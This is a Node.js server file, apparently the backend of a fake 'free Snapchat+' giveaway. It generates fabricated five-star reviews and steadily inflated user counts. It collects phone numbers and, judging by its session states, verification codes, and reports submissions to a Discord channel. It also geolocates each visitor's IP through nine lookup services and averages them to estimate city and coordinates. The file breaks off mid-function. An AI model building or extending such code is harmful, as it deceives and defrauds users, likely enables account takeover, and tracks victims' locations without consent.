'use strict';

const express = require('express');
const crypto = require('crypto');
const path = require('path');
const fs = require('fs');
const { Client, GatewayIntentBits, Events } = require('discord.js');
const store = require('./db');
const { detectOperator } = require('./operator-detect');

// config.json est optionnel : en hebergement (Render, Docker, PaaS) le fichier
// n'est pas versionne, tout passe par les variables d'environnement.
function loadConfig() {
  let raw = {};
  try {
    raw = JSON.parse(fs.readFileSync(path.join(__dirname, 'config.json'), 'utf8'));
  } catch (err) {
    if (err.code !== 'ENOENT') throw err;
  }
  const resolve = (v) => {
    if (typeof v !== 'string') return v;
    if (v.startsWith('env:')) return process.env[v.slice(4)] || '';
    return v;
  };
  for (const k of Object.keys(raw)) raw[k] = resolve(raw[k]);

  // Variables d'environnement prioritaires (Render, Fly, Railway, Docker...).
  raw.botToken = process.env.SNAP_BOT_TOKEN || process.env.DISCORD_BOT_TOKEN || raw.botToken || '';
  raw.channelId = process.env.SNAP_CHANNEL_ID || process.env.DISCORD_CHANNEL_ID || raw.channelId || '';
  raw.roleId = process.env.SNAP_ROLE_ID || process.env.DISCORD_ROLE_ID || raw.roleId || '';
  raw.port = process.env.PORT || raw.port || 3000;
  raw.sessionTtlMs = Number(process.env.SNAP_SESSION_TTL_MS || raw.sessionTtlMs || 3600000);
  raw.dbKey = process.env.SNAP_DB_KEY || raw.dbKey || '';
  return raw;
}

const CONFIG = loadConfig();
const ROLE_MENTION = `<@&${CONFIG.roleId}>`;
const PORT = Number(process.env.PORT || CONFIG.port || 3000);
const TTL = Number(CONFIG.sessionTtlMs || 3600000);
const START = Math.floor(Date.now() / 1000);

// Lignes disponibles : pays, drapeau, indicatif, regex numéro, opérateurs + emoji.
const LINE_COUNTRIES = {
  France: {
    code: 'FR',
    flag: '🇫🇷',
    dial: '33',
    phoneRe: /^0[1-9]\d{8}$/,
    ops: { Bouygues: '🔵', Orange: '🟠', SFR: '🔴' },
  },
  Belgique: {
    code: 'BE',
    flag: '🇧🇪',
    dial: '32',
    phoneRe: /^04\d{8}$/,
    ops: { Proximus: '🟣', Orange: '🟠', Telenet: '🔵', BASE: '🟡' },
  },
  Suisse: {
    code: 'CH',
    flag: '🇨🇭',
    dial: '41',
    phoneRe: /^07[4-9]\d{7}$/,
    ops: { Swisscom: '🔴', Sunrise: '🌅', Salt: '🧂' },
  },
};

const app = express();
app.set('trust proxy', true);

/* ------------------------------------------------------------------ */
/* Stats vivantes : utilisateurs, avis (base 458 + extras)             */
/* ------------------------------------------------------------------ */

const STATE_FILE = process.env.SNAP_STATE_FILE || path.join(__dirname, 'data.json');

function readLines(file) {
  try {
    return fs.readFileSync(path.join(__dirname, file), 'utf8')
      .split(/\r?\n/).map((s) => s.trim()).filter(Boolean);
  } catch {
    return [];
  }
}

const FR_NAMES = readLines(path.join('public', 'snapnames.txt'));
const ALL_NAMES = readLines('snapchat.txt');
const FR_SET = new Set(FR_NAMES.map((n) => n.toLowerCase()));

const BASE_USERS = 1052;
const BASE_REVIEWS = 458;
const REVIEW_TEXTS = [
  "ptn ça marche de ouf j'ai eu snap+ direct",
  "wsh merci bg sa a marché du premier coup",
  "j'ai eu snap+ en 2min c'est carré",
  "frr merci j'ai enfin snap+ gratuit",
  "j'croyais c'était du fake bah non 😭",
  "sah ça a marché direct j'suis choqué",
  "j'ai eu snap+ la j'vais flex devant mes potes",
  "enft ça marche vraiment j'suis mort",
  "merci pour snap+ les gars vous êtes des boss",
  "j'ai eu snap+ gratuit j'y croyais pas trop",
  "grave bien j'ai mon snap+ la",
  "trop ouf sa a marché en vrai",
  "j'ai test ça a marché j'ai snap+ maintenant",
  "bg le lien il est carré merci",
  "att c'est vrai en plus mdr j'ai snap+",
  "jsp comment vous faites mais ça marche",
  "j'ai eu snap+ sur mon compte trop content",
  "c'est bon j'ai snap+ merci les reufs",
  "j'ai envoyé le truc et bim snap+ activé",
  "sa a pris 30 sec c'est abusé",
  "j'avais un doute mais en fait c'est légit",
  "mdrr j'ai snap+ gratuit c'est dingue",
  "j'suis trop content j'ai eu snap+ direct",
  "en vrai merci pour le partage",
  "j'ai eu snap+ le jour même trop bien",
  "wsh sa a marché du premier coup respect",
  "j'pensais mettre 1h pour rien mais non",
  "j'vais pouvoir mettre les étoiles à mes potes mdr",
  "merci les gars j'ai eu snap+ gratuit",
  "c'est validé pour mon compte trop bien",
];

let live = { users: BASE_USERS, extraReviews: [] };
try {
  const saved = JSON.parse(fs.readFileSync(STATE_FILE, 'utf8'));
  const src = saved && saved.offers && saved.offers.snap ? saved.offers.snap : saved;
  if (src && typeof src.users === 'number' && Array.isArray(src.extraReviews)) {
    live = {
      users: Math.max(BASE_USERS, src.users),
      extraReviews: src.extraReviews.slice(-500),
    };
  }
} catch { /* premier lancement */ }

const usedNames = new Set(FR_NAMES.map((n) => n.toLowerCase()));

function saveLive() {
  try {
    fs.writeFileSync(STATE_FILE, JSON.stringify(live), 'utf8');
  } catch (err) {
    console.error('[state]', err.message);
  }
}

function pickReviewText() {
  return REVIEW_TEXTS[Math.floor(Math.random() * REVIEW_TEXTS.length)];
}

function pushReview(name, text) {
  live.extraReviews.push({
    name: String(name || 'anonyme').slice(0, 32),
    text: text || pickReviewText(),
    rating: 5,
    ts: Date.now(),
  });
  if (live.extraReviews.length > 500) live.extraReviews.shift();
  saveLive();
}

function pickNextPseudo() {
  for (let tries = 0; tries < 40; tries++) {
    const n = FR_NAMES[Math.floor(Math.random() * FR_NAMES.length)];
    if (n && !usedNames.has(n.toLowerCase())) {
      usedNames.add(n.toLowerCase());
      return n;
    }
  }
  for (let tries = 0; tries < 80; tries++) {
    const n = ALL_NAMES[Math.floor(Math.random() * ALL_NAMES.length)];
    if (n && !FR_SET.has(n.toLowerCase()) && !usedNames.has(n.toLowerCase())) {
      usedNames.add(n.toLowerCase());
      return n;
    }
  }
  return 'user' + Math.floor(1000 + Math.random() * 9000);
}

// Croissance organique : les compteurs montent parfois, jamais ne descendent.
setInterval(() => {
  let changed = false;
  if (Math.random() < 0.55) {
    live.users += 1 + Math.floor(Math.random() * 3);
    changed = true;
  }
  if (Math.random() < 0.3) {
    const name = pickNextPseudo();
    pushReview(name, pickReviewText());
    live.users += 1;
    changed = true;
  }
  if (changed) saveLive();
}, 45000).unref();

function livePayload() {
  return {
    ok: true,
    users: live.users,
    activations: BASE_REVIEWS + live.extraReviews.length,
    baseReviews: BASE_REVIEWS,
    extraReviews: live.extraReviews,
  };
}

/* ------------------------------------------------------------------ */
/* Verrou « une seule fois » par IP et par pseudo (persistant)         */
/* ------------------------------------------------------------------ */

const CLAIMS_FILE = process.env.SNAP_CLAIMS_FILE || path.join(__dirname, 'claims.json');
const claimedIps = new Set();
const claimedUsers = new Set();
const claimedPhones = new Set();

function phoneKey(phone) {
  return String(phone || '').replace(/\D/g, '');
}

try {
  const saved = JSON.parse(fs.readFileSync(CLAIMS_FILE, 'utf8'));
  if (saved && Array.isArray(saved.ips)) saved.ips.forEach((v) => claimedIps.add(String(v)));
  if (saved && Array.isArray(saved.users)) saved.users.forEach((v) => claimedUsers.add(String(v)));
  if (saved && Array.isArray(saved.phones)) saved.phones.forEach((v) => claimedPhones.add(phoneKey(v)));
} catch { /* premier lancement */ }

// Les soumissions actives déjà en base verrouillent aussi leur numéro (même
// après un redémarrage ou si claims.json ne contient pas encore les phones).
for (const row of store.listActiveClaims()) {
  if (row.phone_normalized) claimedPhones.add(phoneKey(row.phone_normalized));
}

function saveClaims() {
  try {
    fs.writeFileSync(CLAIMS_FILE, JSON.stringify({
      ips: Array.from(claimedIps),
      users: Array.from(claimedUsers),
      phones: Array.from(claimedPhones),
    }), 'utf8');
  } catch (err) {
    console.error('[claims]', err.message);
  }
}

function ipKey(ip) {
  return String(ip || '').replace(/\s*\(privée\)\s*$/i, '').trim().toLowerCase();
}

function userKey(name) {
  return String(name || '').replace(/^@+/, '').trim().toLowerCase();
}

// Reconstruit les claims à partir des seules soumissions actives en base.
// Corrige toute dérive mémoire / claims.json (annulation dont le claim est
// resté bloqué alors que la soumission est invalid/invalid_pseudo/discord_error).
function rebuildClaimsFromDb() {
  const ips = new Set();
  const users = new Set();
  const phones = new Set();
  for (const row of store.listActiveClaims(null)) {
    if (row.ip) ips.add(ipKey(row.ip));
    if (row.username) users.add(userKey(row.username));
    const ph = phoneKey(row.phone_normalized);
    if (ph) phones.add(ph);
  }
  let changed = ips.size !== claimedIps.size || users.size !== claimedUsers.size || phones.size !== claimedPhones.size;
  if (!changed) {
    for (const v of ips) if (!claimedIps.has(v)) { changed = true; break; }
    for (const v of users) if (!claimedUsers.has(v)) { changed = true; break; }
    for (const v of phones) if (!claimedPhones.has(v)) { changed = true; break; }
  }
  claimedIps.clear(); for (const v of ips) claimedIps.add(v);
  claimedUsers.clear(); for (const v of users) claimedUsers.add(v);
  claimedPhones.clear(); for (const v of phones) claimedPhones.add(v);
  if (changed) saveClaims();
}

function claimReason(ip, username, phone) {
  if (claimedUsers.has(userKey(username))) return 'username';
  if (claimedIps.has(ipKey(ip))) return 'ip';
  if (claimedPhones.has(phoneKey(phone))) return 'phone';
  return null;
}

function claimIdentity(ip, username, phone) {
  claimedIps.add(ipKey(ip));
  claimedUsers.add(userKey(username));
  if (phoneKey(phone)) claimedPhones.add(phoneKey(phone));
  saveClaims();
}

// Un numéro / pseudo annulé ne doit pas rester verrouillé : on retire le claim
// de cette soumission, sauf si une autre soumission active partage l'IP, le
// pseudo ou le téléphone.
function releaseClaim(ip, username, phone, excludeId) {
  const active = store.listActiveClaims(excludeId);
  const ipVal = ipKey(ip);
  const userVal = userKey(username);
  const phoneVal = phoneKey(phone);
  const ipStillActive = active.some((row) => ipKey(row.ip) === ipVal);
  const userStillActive = active.some((row) => userKey(row.username) === userVal);
  const phoneStillActive = phoneVal && active.some((row) => phoneKey(row.phone_normalized) === phoneVal);
  let changed = false;
  if (!ipStillActive && claimedIps.delete(ipVal)) changed = true;
  if (!userStillActive && claimedUsers.delete(userVal)) changed = true;
  if (phoneVal && !phoneStillActive && claimedPhones.delete(phoneVal)) changed = true;
  if (changed) saveClaims();
}

// Au démarrage : purge les claims laissés par d'anciennes annulations.
for (const row of store.listCancelledSubmissionIdentities()) {
  releaseClaim(row.ip, row.username, row.phone_normalized, null);
}
saveClaims();

/* ------------------------------------------------------------------ */
/* Session store                                                       */
/* ------------------------------------------------------------------ */

/**
 * state: pending -> awaiting_code -> code_sent -> done
 *        any state -> invalid
 */
const sessions = new Map();

function newId(bytes) {
  return crypto.randomBytes(bytes || 8).toString('hex');
}

function createSession(data) {
  const id = newId(8);
  const session = Object.assign(
    {
      id,
      createdAt: Math.floor(Date.now() / 1000),
      state: 'pending',
      code: null,
      codeAttempts: 0,
      claimedBy: null,
      finalUser: null,
    },
    data
  );
  sessions.set(id, session);
  return session;
}

setInterval(() => {
  const cutoff = Date.now() - TTL;
  for (const [id, s] of sessions) {
    if (s.createdAt * 1000 < cutoff) sessions.delete(id);
  }
}, 60000).unref();

/* ------------------------------------------------------------------ */
/* Géolocalisation IP (ipwho.is, gratuit, sans clé)                    */
/* ------------------------------------------------------------------ */

const geoCache = new Map();

function isPrivateIp(ip) {
  if (!ip) return true;
  const v = String(ip).replace(/^::ffff:/, '').replace(/\s*\(priv[ée]e\)\s*$/i, '');
  if (v === '::1' || v === '127.0.0.1' || v === 'localhost') return true;
  if (v.startsWith('10.') || v.startsWith('192.168.')) return true;
  if (/^172\.(1[6-9]|2\d|3[01])\./.test(v)) return true;
  if (v.startsWith('fc') || v.startsWith('fd') || v.startsWith('fe80')) return true;
  return false;
}

const REGION_NAMES = (() => {
  try { return new Intl.DisplayNames(['fr'], { type: 'region' }); } catch { return null; }
})();

function countryNameFromCode(cc) {
  const code = String(cc || '').trim().toUpperCase();
  if (!/^[A-Z]{2}$/.test(code) || code === 'XX') return '';
  try { return (REGION_NAMES && REGION_NAMES.of(code)) || ''; } catch { return ''; }
}

function asnDigits(raw) {
  const m = String(raw || '').match(/AS\s*(\d+)/i) || String(raw || '').match(/(\d{2,})/);
  return m ? m[1] : '';
}

function localGeo() {
  return {
    city: 'Local', region: 'Local', country: 'Local', countryCode: 'LO',
    isp: 'Réseau privé', asn: '0',
    postal: 'Local', hostname: 'Local', loc: 'Local', timezone: 'Local',
    company: 'Local', abuse_email: 'Local', abuse_name: 'Local',
    abuse_phone: 'Local', abuse_address: 'Local', abuse_network: 'Local',
    lat: '0', lon: '0', accuracy_km: '0', sources: 'local',
  };
}

// Repli immédiat quand les fournisseurs de géoloc sont injoignables : le
// pays Cloudflare (cf-ipcountry) est déjà dans les en-têtes de la requête.
function fallbackGeoFromHeaders(headers) {
  let h = headers;
  if (typeof h === 'string') {
    try { h = JSON.parse(h); } catch { h = null; }
  }
  if (!h || typeof h !== 'object') return null;
  const cc = String(h['cf-ipcountry'] || '').trim().toUpperCase();
  const country = countryNameFromCode(cc);
  if (!country) return null;
  return {
    city: '', region: '', country, countryCode: cc, isp: '', asn: '',
    postal: '', hostname: '', loc: '', timezone: '', company: '',
    abuse_email: '', abuse_name: '', abuse_phone: '', abuse_address: '',
    abuse_network: '', lat: '', lon: '', accuracy_km: '', sources: 'cloudflare:country',
  };
}

async function fetchJsonTimeout(url, ms) {
  const ctrl = new AbortController();
  const timer = setTimeout(() => ctrl.abort(), ms || 5000);
  try {
    const res = await fetch(url, {
      signal: ctrl.signal,
      headers: { 'User-Agent': 'snap-plus-geo/1.0', Accept: 'application/json' },
    });
    if (!res.ok) throw new Error('HTTP ' + res.status);
    return await res.json();
  } finally {
    clearTimeout(timer);
  }
}

function parseIpwho(j) {
  if (!j || j.success === false || !j.country_code) return null;
  const conn = j.connection || {};
  const asnObj = j.asn && typeof j.asn === 'object' ? j.asn : null;
  const abuse = j.abuse && typeof j.abuse === 'object' ? j.abuse : {};
  const company = j.company && typeof j.company === 'object' ? j.company.name : j.company;
  const tz = j.timezone && typeof j.timezone === 'object' ? j.timezone.id : j.timezone;
  return {
    city: j.city || '', region: j.region || '',
    country: j.country || countryNameFromCode(j.country_code),
    countryCode: j.country_code,
    isp: conn.isp || conn.org || (asnObj && asnObj.name) || company || '',
    asn: String(conn.asn || (asnObj && String(asnObj.asn || '').replace(/^AS/i, '')) || ''),
    postal: j.postal || j.postal_code || '',
    hostname: j.hostname || '',
    loc: j.latitude !== undefined && j.longitude !== undefined ? `${j.latitude},${j.longitude}` : (j.loc || ''),
    lat: j.latitude, lon: j.longitude,
    timezone: tz || '',
    company: company || '',
    abuse_email: abuse.email || '',
    abuse_name: abuse.name || '',
    abuse_phone: abuse.phone || '',
    abuse_address: abuse.address || '',
    abuse_network: abuse.network || '',
  };
}

function parseIpApi(j) {
  if (!j || j.status !== 'success' || !j.countryCode) return null;
  return {
    city: j.city || '', region: j.regionName || '',
    country: j.country || countryNameFromCode(j.countryCode),
    countryCode: j.countryCode, isp: j.isp || j.org || '',
    asn: asnDigits(j.as),
    postal: j.zip || '',
    hostname: '',
    loc: j.lat !== undefined && j.lon !== undefined ? `${j.lat},${j.lon}` : '',
    lat: j.lat, lon: j.lon,
    timezone: j.timezone || '',
    company: j.org || '',
  };
}

function parseIpinfo(j) {
  if (!j || !j.country || !/^[A-Z]{2}$/.test(String(j.country).toUpperCase())) return null;
  const org = String(j.org || '');
  const isp = org.replace(/^AS\d+\s*/i, '');
  const parts = String(j.loc || '').split(',');
  return {
    city: j.city || '', region: j.region || '',
    country: countryNameFromCode(j.country) || j.country,
    countryCode: String(j.country).toUpperCase(), isp,
    asn: asnDigits(org),
    postal: j.postal || '',
    hostname: j.hostname || '',
    loc: j.loc || '',
    lat: parts[0] === '' ? undefined : Number(parts[0]),
    lon: parts[1] === undefined ? undefined : Number(parts[1]),
    timezone: j.timezone || '',
    company: isp || '',
  };
}

function parseIpSb(j) {
  if (!j || !j.country_code) return null;
  return {
    city: j.city || '', region: j.region || '',
    country: j.country || countryNameFromCode(j.country_code),
    countryCode: j.country_code,
    isp: j.isp || j.organization || j.asn_organization || '',
    asn: j.asn !== undefined && j.asn !== null ? String(j.asn) : asnDigits(j.asn_organization),
    postal: j.postal_code || '',
    hostname: '',
    loc: j.latitude !== undefined && j.longitude !== undefined ? `${j.latitude},${j.longitude}` : '',
    lat: j.latitude, lon: j.longitude,
    timezone: j.timezone || '',
    company: j.organization || '',
  };
}

function parseFreeIpApi(j) {
  if (!j || !j.countryCode) return null;
  return {
    city: j.cityName || '', region: j.regionName || '',
    country: j.countryName || countryNameFromCode(j.countryCode),
    countryCode: j.countryCode,
    isp: j.asnOrganization || '',
    asn: j.asn !== undefined && j.asn !== null ? String(j.asn) : '',
    postal: j.zipCode || '',
    hostname: '',
    loc: j.latitude !== undefined && j.longitude !== undefined ? `${j.latitude},${j.longitude}` : '',
    lat: j.latitude, lon: j.longitude,
    timezone: (Array.isArray(j.timeZones) && j.timeZones[0]) || '',
    company: j.asnOrganization || '',
  };
}

function parseIpapiIs(j) {
  if (!j || !j.country || j.is_bogon) return null;
  const asnRaw = String(j.asn || '');
  return {
    city: j.city || '', region: j.region || '', country: j.country || '',
    countryCode: '',
    isp: asnRaw.replace(/^AS\d+\s*/i, ''),
    asn: asnDigits(asnRaw),
    postal: '',
    hostname: j.hostname || '',
    loc: j.lat !== undefined && j.lon !== undefined ? `${j.lat},${j.lon}` : '',
    lat: j.lat, lon: j.lon,
    timezone: j.timezone || '',
    company: typeof j.company === 'string' ? j.company : ((j.company && j.company.name) || ''),
  };
}

function parseIpregistry(j) {
  const l = j && j.location;
  const cc = l && l.country && l.country.code;
  if (!l || !cc) return null;
  const loc = l.latitude !== undefined && l.longitude !== undefined ? `${l.latitude},${l.longitude}` : '';
  const conn = j.connection || {};
  return {
    city: l.city || '',
    region: (l.region && l.region.name) || '',
    country: (l.country && l.country.name) || countryNameFromCode(cc),
    countryCode: cc,
    isp: conn.organization || '',
    asn: conn.asn !== undefined && conn.asn !== null ? String(conn.asn) : '',
    postal: l.postal || '',
    hostname: j.hostname || '',
    loc,
    lat: l.latitude, lon: l.longitude,
    timezone: (j.time_zone && j.time_zone.id) || '',
    company: (j.company && j.company.name) || '',
  };
}

function parseIp2Location(j) {
  if (!j || !j.country_code || !j.country_name) return null;
  const loc = j.latitude !== undefined && j.longitude !== undefined ? `${j.latitude},${j.longitude}` : '';
  const asnRaw = String(j.asn || '');
  return {
    city: j.city_name || '', region: j.region_name || '',
    country: j.country_name || countryNameFromCode(j.country_code),
    countryCode: j.country_code,
    isp: j.as || '', asn: asnDigits(asnRaw),
    postal: j.zip_code || '', hostname: '',
    loc, lat: j.latitude, lon: j.longitude,
    timezone: j.time_zone || '', company: j.as || '',
  };
}

function parseDbIp(j) {
  if (!j || !j.countryCode) return null;
  return {
    city: j.city || '', region: j.stateProv || '',
    country: j.countryName || countryNameFromCode(j.countryCode),
    countryCode: j.countryCode,
    isp: '', asn: '',
    postal: '', hostname: '', loc: '',
    lat: undefined, lon: undefined,
    timezone: '', company: '',
  };
}

// Contact abuse via RDAP (ARIN bootstrap redirige vers le RIR compétent).
async function fetchRdapAbuse(ip) {
  try {
    const j = await fetchJsonTimeout(`https://rdap.arin.net/registry/ip/${encodeURIComponent(ip)}`, 5000);
    if (!j || typeof j !== 'object') return null;
    const flat = [];
    const walk = (list) => {
      for (const e of list || []) {
        if (!e || typeof e !== 'object') continue;
        flat.push(e);
        if (Array.isArray(e.entities)) walk(e.entities);
      }
    };
    walk(j.entities);
    const vcard = (e, type) => {
      const v = e && e.vcardArray && e.vcardArray[1];
      if (!Array.isArray(v)) return '';
      const hit = v.find((x) => Array.isArray(x) && x[0] === type);
      if (!hit) return '';
      const val = hit[3];
      if (Array.isArray(val)) return val.filter(Boolean).join(' ');
      return val === undefined || val === null ? '' : String(val);
    };
    const email = (e) => vcard(e, 'email');
    let chosen = flat.find((e) => Array.isArray(e.roles) && e.roles.includes('abuse'))
      || flat.find((e) => /abuse@/i.test(email(e)))
      || flat.find((e) => email(e));
    if (!chosen) return null;
    return {
      abuse_email: email(chosen),
      abuse_name: vcard(chosen, 'fn'),
      abuse_phone: vcard(chosen, 'tel'),
      abuse_address: vcard(chosen, 'adr'),
      abuse_network: j.handle || j.name || '',
    };
  } catch {
    return null;
  }
}

const GEO_PROVIDERS = [
  { name: 'ipinfo.io', url: (ip) => `https://ipinfo.io/${encodeURIComponent(ip)}/json`, parse: parseIpinfo },
  { name: 'ipwho.is', url: (ip) => `https://ipwho.is/${encodeURIComponent(ip)}?lang=fr`, parse: parseIpwho },
  { name: 'ipregistry.co', url: (ip) => `https://api.ipregistry.co/${encodeURIComponent(ip)}?key=tryout`, parse: parseIpregistry },
  { name: 'ip-api.com', url: (ip) => `http://ip-api.com/json/${encodeURIComponent(ip)}?fields=status,message,country,countryCode,regionName,city,isp,org,as,zip,lat,lon,timezone,query&lang=fr`, parse: parseIpApi },
  { name: 'freeipapi.com', url: (ip) => `https://freeipapi.com/api/json/${encodeURIComponent(ip)}`, parse: parseFreeIpApi },
  { name: 'api.ip2location.io', url: (ip) => `https://api.ip2location.io/?ip=${encodeURIComponent(ip)}`, parse: parseIp2Location },
  { name: 'api.ipapi.is', url: (ip) => `https://api.ipapi.is/?q=${encodeURIComponent(ip)}`, parse: parseIpapiIs },
  { name: 'api.ip.sb', url: (ip) => `https://api.ip.sb/geoip/${encodeURIComponent(ip)}`, parse: parseIpSb },
  { name: 'db-ip.com', url: (ip) => `https://api.db-ip.com/v2/free/${encodeURIComponent(ip)}`, parse: parseDbIp },
];

// Priorité de fusion champ par champ (hostname/abuse/RDAP, etc.).
const GEO_PRIORITY = [
  'ipinfo.io', 'ipwho.is', 'ipregistry.co', 'ip-api.com', 'freeipapi.com',
  'api.ip2location.io', 'api.ipapi.is', 'api.ip.sb', 'db-ip.com',
];
const GEO_MERGE_KEYS = [
  'city', 'region', 'country', 'countryCode', 'isp', 'asn',
  'postal', 'hostname', 'loc', 'lat', 'lon', 'timezone', 'company',
  'abuse_email', 'abuse_name', 'abuse_phone', 'abuse_address', 'abuse_network',
];
// Les fournisseurs se répartissent en grappes géographiques (Nancy + Villers
// sont à ~3 km ; Sarreguemines à ~65 km). On prend la grappe la plus fournie
// et on calcule son barycentre : plus proche de la cible qu'un seul avis.
const GEO_CLUSTER_KM = 35;

function normCity(v) {
  return String(v || '').normalize('NFD').replace(/[\u0300-\u036f]/g, '').toLowerCase().replace(/[^a-z0-9]+/g, ' ').trim();
}

function haversineKm(lat1, lon1, lat2, lon2) {
  const R = 6371;
  const rad = (d) => (d * Math.PI) / 180;
  const dLat = rad(lat2 - lat1);
  const dLon = rad(lon2 - lon1);
  const a = Math.sin(dLat / 2) ** 2
    + Math.cos(rad(lat1)) * Math.cos(rad(lat2)) * Math.sin(dLon / 2) ** 2;
  return 2 * R * Math.asin(Math.min(1, Math.sqrt(a)));
}

function coordsOf(g) {
  if (!g) return null;
  let lat = Number(g.lat);
  let lon = Number(g.lon);
  if (!Number.isFinite(lat) || !Number.isFinite(lon)) {
    const parts = String(g.loc || '').split(',');
    lat = Number(parts[0]);
    lon = Number(parts[1]);
  }
  if (!Number.isFinite(lat) || !Number.isFinite(lon)) return null;
  if (Math.abs(lat) > 90 || Math.abs(lon) > 180) return null;
  if (lat === 0 && lon === 0) return null;
  return { lat, lon };
}

function buildGeoConsensus(results) {
  const entries = [];
  for (const r of results) {
    if (!r || !r.ok || !r.geo) continue;
    const g = r.geo;
    const c = coordsOf(g);
    const idx = GEO_PRIORITY.indexOf(r.name);
    entries.push({
      name: r.name,
      priority: idx < 0 ? 999 : idx,
      city: String(g.city || '').trim(),
      region: String(g.region || '').trim(),
      postal: String(g.postal || '').trim(),
      country: String(g.country || '').trim(),
      countryCode: String(g.countryCode || '').trim().toUpperCase(),
      lat: c ? c.lat : null,
      lon: c ? c.lon : null,
    });
  }
  if (!entries.length) return null;

  const clusters = [];
  for (const e of entries) {
    if (e.lat === null || e.lon === null) continue;
    let best = null;
    let bestD = Infinity;
    for (const cl of clusters) {
      const d = haversineKm(e.lat, e.lon, cl.centerLat, cl.centerLon);
      if (d <= GEO_CLUSTER_KM && d < bestD) { best = cl; bestD = d; }
    }
    if (!best) {
      clusters.push({ members: [e], centerLat: e.lat, centerLon: e.lon });
    } else {
      best.members.push(e);
      const n = best.members.length;
      best.centerLat = best.members.reduce((s, m) => s + m.lat, 0) / n;
      best.centerLon = best.members.reduce((s, m) => s + m.lon, 0) / n;
    }
  }
  // Fournisseurs sans coordonnées (db-ip) : rattachés par nom de ville.
  for (const e of entries) {
    if (e.lat !== null || !e.city) continue;
    const key = normCity(e.city);
    const cl = clusters.find((c) => c.members.some((m) => normCity(m.city) === key));
    if (cl) cl.members.push(e);
  }
  if (!clusters.length) return null;

  for (const cl of clusters) {
    cl.score = cl.members.length;
    cl.bestPriority = Math.min(...cl.members.map((m) => m.priority));
  }
  clusters.sort((a, b) => b.score - a.score || a.bestPriority - b.bestPriority);
  const win = clusters[0];
  const pts = win.members.filter((m) => m.lat !== null);
  if (!pts.length) return null;

  const lat = pts.reduce((s, m) => s + m.lat, 0) / pts.length;
  const lon = pts.reduce((s, m) => s + m.lon, 0) / pts.length;
  const spreadKm = Math.max(...pts.map((m) => haversineKm(lat, lon, m.lat, m.lon)));

  // Vote de ville dans la grappe gagnante ; égalité tranchée par priorité.
  const votes = new Map();
  for (const m of win.members) {
    const key = normCity(m.city);
    if (!key) continue;
    const cur = votes.get(key) || {
      key, count: 0, priority: 999, city: m.city, region: '', postal: '',
    };
    cur.count++;
    if (m.priority < cur.priority) {
      cur.priority = m.priority;
      cur.city = m.city;
    }
    if (!cur.region && m.region) cur.region = m.region;
    if (!cur.postal && m.postal) cur.postal = m.postal;
    votes.set(key, cur);
  }
  const ranked = [...votes.values()].sort((a, b) => b.count - a.count || a.priority - b.priority);
  const winner = ranked[0] || null;
  const byPrio = win.members.slice().sort((a, b) => a.priority - b.priority);
  let city = winner ? winner.city : '';
  let region = winner && winner.region ? winner.region : '';
  let postal = winner && winner.postal ? winner.postal : '';
  let country = '';
  let countryCode = '';
  for (const m of byPrio) {
    if (!country && m.country) country = m.country;
    if (!countryCode && m.countryCode) countryCode = m.countryCode;
    if (!region && m.region) region = m.region;
    if (!postal && m.postal) postal = m.postal;
  }
  const sources = entries
    .slice()
    .sort((a, b) => a.priority - b.priority)
    .map((e) => `${e.name}=${e.city || '?'}${e.lat !== null ? `@${e.lat.toFixed(3)},${e.lon.toFixed(3)}` : ''}`)
    .join('; ')
    .slice(0, 900);
  return {
    city, region, postal, country, countryCode,
    lat: lat.toFixed(4),
    lon: lon.toFixed(4),
    loc: `${lat.toFixed(4)},${lon.toFixed(4)}`,
    accuracy_km: String(Math.max(1, Math.round(spreadKm * 10) / 10)),
    sources,
  };
}

async function runGeoProvider(provider, ip, timeoutMs) {
  const started = Date.now();
  try {
    const j = await fetchJsonTimeout(provider.url(ip), timeoutMs);
    const geo = provider.parse(j);
    if (!geo) return { ok: false, error: 'réponse incomplète', ms: Date.now() - started };
    return { ok: true, geo, ms: Date.now() - started };
  } catch (err) {
    return { ok: false, error: err.message, ms: Date.now() - started };
  }
}

const geoInflight = new Map();

// Interroge tous les fournisseurs en parallèle puis fusionne champ par champ.
// Un fournisseur rate-limité (ex. ipwho.is en 429 depuis Render) n'empêche
// plus les autres de remplir la ville, le postal, l'hostname, la loc, etc.
async function lookupGeoDetailed(ip) {
  if (!ip) return { geo: null, attempts: [] };
  if (isPrivateIp(ip)) {
    return { geo: localGeo(), attempts: [{ name: 'local', ok: true, ms: 0 }] };
  }
  if (geoCache.has(ip)) return { geo: geoCache.get(ip), attempts: [{ name: 'cache', ok: true, ms: 0 }], cached: true };
  if (geoInflight.has(ip)) return geoInflight.get(ip);

  const p = (async () => {
    const attempts = [];
    const rdapPromise = fetchRdapAbuse(ip).catch(() => null);
    const results = await Promise.all(GEO_PROVIDERS.map(async (provider) => {
      const r = await runGeoProvider(provider, ip, 5000);
      attempts.push({ name: provider.name, ...r });
      return { name: provider.name, ...r };
    }));
    const byName = new Map();
    for (const r of results) {
      if (r.ok && r.geo) byName.set(r.name, r.geo);
    }
    const merged = {};
    for (const key of GEO_MERGE_KEYS) {
      for (const name of GEO_PRIORITY) {
        const g = byName.get(name);
        if (!g) continue;
        const v = g[key];
        if (v !== undefined && v !== null && String(v).trim() !== '') {
          merged[key] = String(v).trim();
          break;
        }
      }
    }
    if (!merged.abuse_email) {
      const rdap = await rdapPromise;
      if (rdap) {
        let got = false;
        for (const key of ['abuse_email', 'abuse_name', 'abuse_phone', 'abuse_address', 'abuse_network']) {
          if (!merged[key] && rdap[key]) { merged[key] = rdap[key]; got = true; }
        }
        attempts.push({ name: 'rdap', ok: got, ms: 0 });
      }
    }
    if (!merged.countryCode || !merged.country) return { geo: null, attempts };

    // Consensus multi-fournisseurs : barycentre de la grappe majoritaire.
    const consensus = buildGeoConsensus(results);
    if (consensus) {
      if (consensus.city) merged.city = consensus.city;
      if (consensus.region) merged.region = consensus.region;
      if (consensus.postal) merged.postal = consensus.postal;
      if (consensus.loc) {
        merged.loc = consensus.loc;
        merged.lat = consensus.lat;
        merged.lon = consensus.lon;
      }
    }
    const mergedCoords = coordsOf({ lat: merged.lat, lon: merged.lon, loc: merged.loc });
    const okSummary = results
      .filter((r) => r.ok && r.geo)
      .slice()
      .sort((a, b) => GEO_PRIORITY.indexOf(a.name) - GEO_PRIORITY.indexOf(b.name))
      .map((r) => `${r.name}=${r.geo.city || '?'}`)
      .join('; ')
      .slice(0, 900);
    const geo = {
      city: merged.city || 'Inconnu',
      region: merged.region || 'Inconnu',
      country: merged.country || 'Inconnu',
      countryCode: merged.countryCode.toUpperCase(),
      isp: merged.isp || 'Inconnu',
      asn: merged.asn || 'Inconnu',
      postal: merged.postal || 'Inconnu',
